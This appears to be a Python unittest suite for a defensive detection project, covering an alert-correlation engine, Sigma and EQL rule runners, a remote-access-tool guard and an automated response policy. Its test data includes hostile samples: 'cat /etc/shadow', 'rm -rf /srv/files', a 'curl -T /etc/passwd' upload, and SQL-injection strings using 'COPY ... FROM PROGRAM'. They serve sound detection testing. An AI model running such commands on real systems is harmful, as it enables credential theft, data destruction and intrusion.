"""python3 -m unittest discover tests      (needs the packages in requirements.txt, no internet and no recordings)"""
import datetime as dt, json, os, sys, tempfile, unittest
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__))); sys.path.insert(0, ROOT)
from correlate.engine import Engine, Stages, match
from correlate.pipeline import login_alarms, net_links
from detect import eql_run, readers, rmm, sigma_run
from respond.live import decide

ORDER = ["initial-access", "execution", "persistence", "privilege-escalation", "stealth", "defense-impairment", "credential-access", "discovery", "lateral-movement", "collection", "command-and-control", "exfiltration", "impact"]


class Fake:
    order = ORDER; name = {x: x for x in ORDER}


def al(t, host, rule, level, *stages, family=""): return dict(time=t, host=host, rule=rule, title=rule, level=level, stages=set(stages), family=family)


BREAK_IN = [al(0, "web", "login", "high", "initial-access"), al(60, "web", "shell", "medium", "execution"), al(120, "web", "cron", "medium", "persistence"), al(180, "web", "look", "low", "discovery"),
            al(240, "web", "hashes", "high", "credential-access"), al(300, "web", "wipe", "medium", "defense-impairment"), al(400, "files", "send", "medium", "exfiltration"), al(500, "files", "lock", "medium", "impact")]


class EngineTest(unittest.TestCase):
    def run_all(self, alarms, links=()):
        e = Engine(Fake); [e.link(*l) for l in links]; [e.feed(a) for a in alarms]; return e

    def test_one_alarm_counts_for_one_stage_only(self):
        self.assertEqual(len(match({"a": {"persistence", "stealth", "execution"}})), 1)
        self.assertEqual(len(match({"a": {"persistence", "stealth"}, "b": {"persistence"}})), 2)

    def test_kill_chain_fires_and_follows_the_login(self):
        e = self.run_all(BREAK_IN, [(350, "web", "files", "port 22", "control")]); ids = [f["id"] for f in e.log]
        for want in ("foothold", "takeover", "kill-chain", "spread", "theft-or-damage"): self.assertIn(want, ids)
        self.assertEqual(e.story("web"), {"web", "files"})

    def test_no_link_no_shared_story(self):
        self.assertEqual(self.run_all(BREAK_IN).story("web"), {"web"})

    def test_reading_from_a_healthy_server_is_not_spread(self):
        e = self.run_all(BREAK_IN, [(350, "web", "files", "port 443", "fetch")]); self.assertNotIn("files", e.story("web"))

    def test_the_same_small_alarm_everywhere_is_set_aside(self):
        e = self.run_all([al(i, f"h{i}", "new-user", "medium", "persistence") for i in range(5)]); self.assertFalse(any(e.first[h] for h in e.first))

    def test_a_high_alarm_everywhere_is_kept(self):
        e = self.run_all([al(i, f"h{i}", "worm", "high", "impact") for i in range(5)]); self.assertEqual(sum(len(v) for v in e.first.values()), 5)

    def test_loud_but_repetitive_computer_stays_quiet(self):
        e = self.run_all([al(t, "build", f"r{t % 4}", "low" if t % 4 else "medium", "discovery") for t in range(0, 4000)]); self.assertEqual(e.log, [])

    def test_what_is_usual_loses_weight_and_what_is_new_gains(self):
        d = 86400; e = self.run_all([al(h * 3600, "pc", "daily", "medium", "discovery") for h in range(30)]); self.assertEqual(e.usual(al(31 * 3600, "pc", "daily", "medium")), "informational")
        self.assertEqual(e.usual(al(31 * 3600, "pc", "never-seen", "medium")), "high"); self.assertEqual(e.usual(al(31 * 3600, "new-pc", "never-seen", "medium")), "medium")

    def test_artex(self):
        self.assertEqual([f["id"] for f in self.run_all([al(0, "db", "zz", "high", "execution", family="artex")]).log], ["artex"])
        self.assertEqual(self.run_all([al(0, "db", "banner", "low", "execution", family="artex")]).log, [])
        self.assertEqual([f["id"] for f in self.run_all([al(0, "db", "banner", "low", family="artex"), al(9, "db", "intent", "medium", family="artex")]).log], ["artex"])


class LoginTest(unittest.TestCase):
    E = lambda s, t, ok, src="9.9.9.9", dst="web": dict(kind="login", time=t, Computer=dst, Outcome=ok, User="u", SourceIp=src)

    def test_guessing_then_success(self):
        a, _ = login_alarms([self.E(i, "failure") for i in range(6)] + [self.E(9, "success")], {}); self.assertEqual([x["rule"] for x in a], ["login-guess", "login-after"])

    def test_a_normal_login_is_no_alarm(self):
        a, l = login_alarms([self.E(1, "failure"), self.E(2, "success", "10.0.0.5")], {"10.0.0.5": "desk"}); self.assertEqual(a, []); self.assertEqual(l[0][1:3], ("desk", "web"))

    def test_name_lookups_are_not_links(self):
        n = lambda p: dict(kind="network", time=1, Computer="a", DestinationIp="10.0.0.2", DestinationPort=p); self.assertEqual(list(net_links([n(53), n(41000)], {"10.0.0.2": "b"})), []); self.assertEqual(len(list(net_links([n(22)], {"10.0.0.2": "b"}))), 1)


class ReaderTest(unittest.TestCase):
    LOG = ['type=SYSCALL msg=audit(100.5:7): arch=c000003e syscall=59 success=yes exit=0 items=2 ppid=10 pid=11 uid=0 comm="cat" exe="/usr/bin/cat" key="x"\x1dSYSCALL=execve UID="root"',
           'type=EXECVE msg=audit(100.5:7): argc=2 a0="cat" a1=2F6574632F736861646F77', 'type=CWD msg=audit(100.5:7): cwd="/root"',
           'type=USER_AUTH msg=audit(101.0:8): pid=1 uid=0 msg=\'op=password acct="bob" exe="/usr/sbin/sshd" hostname=? addr=9.9.9.9 terminal=ssh res=failed\'']

    def test_audit(self):
        ev = list(readers.audit_records(self.LOG, "h")); p = [e for e in ev if e["kind"] == "process"][0]; self.assertEqual((p["Image"], p["CommandLine"], p["User"]), ("/usr/bin/cat", "cat /etc/shadow", "root"))
        self.assertEqual([(e["Outcome"], e["User"], e["SourceIp"]) for e in ev if e["kind"] == "login"], [("failure", "bob", "9.9.9.9")])


def proc(cmd, img, win=False): return dict(kind="windows", Channel="Microsoft-Windows-Sysmon/Operational", EventID=1, Image=img, CommandLine=cmd) if win else dict(kind="process", Image=img, CommandLine=cmd)


class RuleTest(unittest.TestCase):
    def hits(self, folder, platform, events):
        rules, bad = sigma_run.load([f"{ROOT}/detect/rules/{folder}"], platform); self.assertFalse(bad, bad); h, err = sigma_run.run(events, rules); self.assertFalse(err, err); return {n for _, n in h}

    def test_linux_rules(self):
        bad = [proc("cat /etc/shadow", "/usr/bin/cat"), proc("bash -p", "/bin/bash"), proc("rm -rf /srv/files", "/bin/rm"), proc("tcpdump -A", "/usr/bin/tcpdump")]
        good = [proc("stat -c %a /etc/shadow", "/usr/bin/stat"), proc("sh -c df -P", "/bin/sh"), proc("rm -rf /tmp/build", "/bin/rm"), proc("nsenter -t 1 -m systemctl is-active -q x", "/usr/bin/nsenter")]
        self.assertEqual(self.hits("linux", "linux", bad + good), {0, 1, 2, 3})

    def test_artex_windows(self):
        w = "C:\\Windows\\System32\\cmd.exe"; bad = ["cmd /c echo ==EC2==", "cmd /c type i94_pth_marker13.txt", "cmd /c zz201_run.cmd", "powershell -NoProfile -Command Write-Output OKQUOTED"]; good = ["copy i386-pc\\a.dll", "gcc i686-w64-mingw32", "pizza zz9", "pzz12_a", "echo hello == world"]
        self.assertEqual(self.hits("artex/windows", "windows", [proc(c, w, True) for c in bad + good]), {0, 1, 2, 3})

    def test_artex_linux(self):
        bad = ["bash -c echo ===WEBCONFIG===", "cat /tmp/zzorig.txt", "sh i12-recon.sh"]; good = ["dpkg --add-architecture i386", "ls /usr/lib/i386-linux-gnu", "pizza zz9"]
        self.assertEqual(self.hits("artex/linux", "linux", [proc(c, "/bin/sh") for c in bad + good]), {0, 1, 2})


class FrameworkTest(unittest.TestCase):
    @unittest.skipUnless(os.path.exists(f"{ROOT}/frameworks/enterprise/matrix.json"), "run tools/setup_worktrees.sh first")
    def test_stages(self):
        s = Stages(); self.assertEqual(s.for_tags(["attack.credential-access", "attack.t1003.008"]), ({"credential-access"}, ["T1003.008"])); self.assertIn("persistence", s.for_tags(["attack.t1053.003"])[0])


class WebTest(unittest.TestCase):
    """What one visitor does to a web server."""
    def test_visitors(self):
        from detect import web
        ev = [web.event(i * .1, "6.6.6.6", "shop", "GET", f"/x{i}", "", 404, "Mozilla") for i in range(120)]
        ev += [web.event(100 + i * .1, "6.6.6.6", "shop", "POST", "/admin/Default.aspx", "", 200, "python-requests/2") for i in range(120)]
        ev += [web.event(200 + i, "6.6.6.6", "shop", "GET", "/", "", 200, a) for i, a in enumerate(["sqlmap/1", "ffuf", "curl/8"])]
        self.assertEqual({a["rule"] for a in web.visitor_alarms(ev)}, {"web-scan", "web-guess", "web-tools"})

    def test_a_normal_visitor_is_no_alarm(self):
        from detect import web
        self.assertEqual(web.visitor_alarms([web.event(i * 5, "5.5.5.5", "shop", "GET", f"/page{i}", "", 200, "Mozilla") for i in range(300)]), [])

    def test_artex_web_rules(self):
        from detect import web
        rules, bad = sigma_run.load([f"{ROOT}/detect/rules/artex/web"], "windows"); self.assertFalse(bad)
        ev = [web.event(0, "6.6.6.6", "shop", "GET", "/", "", 200, a) for a in ("artex-recon/1.0", "norma/0.4", "Mozilla/5.0", "portal-assessment-check/1.0")]
        hits, errors = sigma_run.run(ev, rules); self.assertFalse(errors); self.assertEqual({n for _, n in hits}, {0, 1, 3})

    def test_artex_names_in_web_addresses(self):
        from detect import web
        rules, bad = sigma_run.load([f"{ROOT}/detect/rules/artex/web", f"{ROOT}/detect/rules/web"], "windows"); self.assertFalse(bad)
        q = ["ref=X%27%3B+CREATE+TABLE+artx_9d2f5d30%28line+text%29", "ref=artex-probe-145", "file=i230_ws02.txt", "ref=X';COPY t FROM PROGRAM 'id'", "q=artex+ceiling+removal", "lang=i18n_en", "file=ui3_button", "text=please+copy+it+to+the+program+folder"]
        hits, errors = sigma_run.run([web.event(0, "6.6.6.6", "shop", "GET", "/a", x, 200, "Mozilla") for x in q], rules); self.assertFalse(errors); self.assertEqual({n for _, n in hits}, {0, 1, 2, 3})

    def test_kubernetes_rules(self):
        rules, bad = sigma_run.load([f"{ROOT}/detect/rules/cloud"], "windows"); self.assertFalse(bad); e = lambda **k: dict(dict(kind="k8s", time=0, Computer="cluster", User="", Verb="get", Resource="pods", Namespace="shop", Status=200, UserAgent=""), **k)
        ev = [e(User="system:serviceaccount:shop:app", UserAgent="curl/8.5.0"), e(User="ann", Verb="list", Resource="secrets", Namespace="", UserAgent="kubectl/1.3"), e(User="system:serviceaccount:shop:app", UserAgent="app/1.0 client-go"), e(User="system:kube-controller-manager", Verb="list", Resource="secrets", Namespace="")]
        hits, errors = sigma_run.run(ev, rules); self.assertFalse(errors); self.assertEqual({n for _, n in hits}, {0, 1})


class RemoteToolTest(unittest.TestCase):
    """A made-up tool list, so this needs no download."""
    def setUp(self):
        d = self.dir = tempfile.mkdtemp(); os.makedirs(f"{d}/yaml")
        put = lambda n, name, files, web: open(f"{d}/yaml/{n}.yaml", "w").write(json.dumps(dict(Name=name, Details=dict(PEMetadata=files, InstallationPaths=[]), Artifacts=dict(Network=[dict(Domains=web)]))))
        put("a", "AnyDesk", [dict(Filename="anydesk.exe", Product="AnyDesk", OriginalFileName="AnyDesk.exe")], ["*.net.anydesk.com"]); put("s", "ScreenConnect", [dict(Filename="ScreenConnect.ClientService.exe")], ["*.screenconnect.com"]); put("o", "Overlord", [dict(Filename="svchost.exe")], [])
    def guard(self, **ok): open(f"{self.dir}/ok.yml", "w").write(json.dumps(ok)); return rmm.Guard(self.dir, f"{self.dir}/ok.yml")
    def start(self, image, cmd="", **k): return dict(kind="windows", EventID=1, Channel="Microsoft-Windows-Sysmon/Operational", time=1, Computer="pc1", Image=image, CommandLine=cmd or image, **k)
    def levels(self, g, *ev): return [a["level"] for a in g.alarms(ev)]

    def test_a_tool_nobody_approved_is_critical(self): self.assertEqual(self.levels(self.guard(), self.start(r"C:\Users\kim\Downloads\AnyDesk.exe")), ["critical"])
    def test_renaming_does_not_help(self): self.assertEqual(self.levels(self.guard(), self.start(r"C:\Users\kim\Downloads\invoice.exe", Product="AnyDesk")), ["critical"])
    def test_an_approved_tool_is_only_noted(self): self.assertEqual(self.levels(self.guard(approved=[dict(tool="AnyDesk")]), self.start(r"C:\Program Files\AnyDesk\AnyDesk.exe")), ["informational"])
    def test_approved_but_only_for_the_help_desk(self): self.assertEqual(self.levels(self.guard(approved=[dict(tool="AnyDesk", computers=["helpdesk-*"])]), self.start(r"C:\AnyDesk\AnyDesk.exe")), ["critical"])
    def test_right_tool_wrong_owner(self):
        g = self.guard(approved=[dict(tool="ScreenConnect", ours=["ours-relay.screenconnect.com"], account_in="[?&]h=([^&]+)")]); p = r"C:\x\ScreenConnect.ClientService.exe"
        self.assertEqual(self.levels(g, self.start(p, p + " ?e=Access&h=ours-relay.screenconnect.com&p=443")), ["informational"]); self.assertEqual(self.levels(g, self.start(p, p + " ?e=Access&h=thief-relay.screenconnect.com&p=443")), ["critical"])
    def test_ordinary_windows_names_stay_quiet(self): self.assertEqual(self.levels(self.guard(), self.start(r"C:\Windows\System32\svchost.exe")), [])
    def test_one_critical_sign_is_a_story(self):
        a = self.guard().alarms([self.start(r"C:\Users\kim\Downloads\AnyDesk.exe")]); e = Engine(Fake); [e.feed(x) for x in a]; self.assertEqual([f["id"] for f in e.log], ["remote-tool"])


class RespondTest(unittest.TestCase):
    policy = dict(act_on={"kill-chain": 4, "remote-tool": 0}, computers=dict(web01="auto", build01="ask"), default="ask", planned_work=[{"computer": "web01", "from": "2026-12-31 22:00", "to": "2026-12-31 23:00"}])
    story = lambda self, id, strong, *hosts: dict(id=id, strong=["x"] * strong, hosts=hosts)
    def test_strong_story_cuts_off_and_the_rest_asks(self): self.assertEqual(decide(self.policy, self.story("kill-chain", 4, "web01", "build01", "new"), 0), [("web01", "auto"), ("build01", "ask"), ("new", "ask")])
    def test_weak_story_does_nothing(self): self.assertEqual(decide(self.policy, self.story("kill-chain", 3, "web01"), 0), []); self.assertEqual(decide(self.policy, self.story("foothold", 9, "web01"), 0), [])
    def test_planned_work_turns_acting_into_asking(self): self.assertEqual(decide(self.policy, self.story("kill-chain", 5, "web01"), dt.datetime(2026, 12, 31, 22, 30).timestamp()), [("web01", "ask")])


class ElasticTest(unittest.TestCase):
    ev = [dict(kind="process", time=t, Computer="web", ProcessId=t, ParentProcessId=1, Image=i, CommandLine=c, ParentImage=p, ParentCommandLine=p, User="root") for t, i, c, p in ((1, "/usr/bin/sudo", "sudo -l", "/bin/bash"), (2, "/usr/bin/curl", "curl -T /etc/passwd http://x", "/usr/bin/apt"), (3, "/usr/bin/curl", "curl -T /etc/passwd http://x", "/bin/bash"), (4, "/usr/bin/id", "id", "/bin/bash"))]
    def hits(self, text): steps, span = eql_run.compile_rule(text); return [i for _, i in eql_run.run(self.ev, [dict(steps=steps, span=span)])]
    def test_words_and_wildcards(self): self.assertEqual(self.hits('process where host.os.type == "linux" and process.name in ("curl", "wget") and process.args : ("-T", "--upload*")'), [1, 2])
    def test_exceptions(self): q = 'process where process.name == "curl" and not process.parent.executable : "/usr/bin/apt*"'; self.assertEqual(self.hits(q), [2]); self.assertEqual(eql_run.exceptions(q), ["/usr/bin/apt*"])
    def test_steps_in_order(self): self.assertEqual(self.hits('sequence by host.id with maxspan=5s [process where process.name == "sudo"] [process where process.name == "id"]'), [3]); self.assertEqual(self.hits('sequence by host.id with maxspan=1s [process where process.name == "sudo"] [process where process.name == "id"]'), [])
    def test_a_rule_about_something_we_never_see_is_left_out(self):
        with self.assertRaises(NotImplementedError): eql_run.compile_rule('process where process.real_user.id != "0"')


if __name__ == "__main__":
    unittest.main()
